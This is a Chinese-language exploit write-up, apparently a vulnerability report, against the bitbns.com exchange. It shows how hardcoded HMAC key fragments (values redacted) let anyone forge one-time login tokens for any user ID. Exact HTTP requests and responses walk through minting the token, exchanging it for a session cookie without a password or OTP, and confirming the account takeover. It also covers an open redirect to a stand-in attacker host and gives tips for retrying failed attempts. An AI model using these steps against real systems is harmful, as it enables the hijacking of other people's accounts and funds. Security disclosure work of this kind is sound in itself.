# bitbns：硬编码 HMAC key 铸 MOTP → 免密登录 + 开放重定向

## 前置
- https://bitbns.com，直连（requests trust_env=False）
- key 两段常量写死在前端 app bundle / app_call 签名逻辑：
    key = KEY_PRE + str(ts) + KEY_MID + str(uid)
    sig = HMAC_SHA256(key, "&time=%s&uid=%s" % (ts, uid))
  KEY_PRE / KEY_MID 从 bundle 现取（此处 <REDACTED>），故签名可离线计算、任意 uid 可铸票

## Step 1 铸票
POST https://bitbns.com/order/generateSecureMOTP/
Content-Type: application/x-www-form-urlencoded
Source: app_call
xsrf-token: <已登录会话的 XSRF-TOKEN>
Cookie: session-new-memcache=<已登录会话>

time=<ts>&signature=<HMAC>
-> 200 [{"status":1,"token":"<MOTP>"}]

## Step 2 干净会话兑换登录态（不跟随跳转）
GET https://bitbns.com/order/secureLoginMOTP?token=<MOTP>&url=https%3A%2F%2Fevil-probe.example%2Fpwn
（新 Session，无 Cookie；allow_redirects=False）
-> 302 len=52 ct=text/plain
   Location: https://evil-probe.example/pwn              <-- 开放重定向
   Set-Cookie: _csrf=<...>; Path=/
   Set-Cookie: session-new-memcache=s%3A<...>; Path=/; Expires=...2030; HttpOnly   <-- 登录态
   Body: Found. Redirecting to https://evil-probe.example/pwn
=> token 本身即 bearer，不依赖原会话 Cookie

## Step 3 确认登进谁的账号
GET https://bitbns.com/order/isLoggedIn/   （带 Step 2 cookie jar）
-> 200 [{"status":1,"country":0,"phone_verified":0,"video_kyc":0,"process_done":-11,
         "msg":"Logged in.","login_id":<LOGIN_ID>}]

GET https://bitbns.com/order/getMyReferralID/
-> 200 [{"status":1,"data":"https://ref.bitbns.com/<UID>"}]
=> 登录身份与签名 uid 一致，免 OTP / 免密码完成接管

## 对照
- 非法 token：GET secureLoginMOTP?token=deadbeef...&url=evil
  -> 200 [{"status":0,"msg":"Invalid token sent"}]
- 合法 token 二次使用
  -> 200 [{"status":0,"msg":"Looks like OTP has already been used"}]   （一次性，但可无限重铸）
- 干净会话必须先拿到 302 下发的 session-new-memcache，再打 isLoggedIn 才 200

## 判据 / 失败原因
- 成立：无 Cookie 会话换到 session-new-memcache 且 isLoggedIn status=1
- 302 无 Set-Cookie：token 已用/过期 → 重新铸票
- 400/401：key 片段版本不对或 time 偏差过大 → 重取 ts 并校时
- 跟随重定向会丢原始 302 头，务必 allow_redirects=False
- url 参数无白名单 → 兼作开放重定向，可与钓鱼/回调链叠加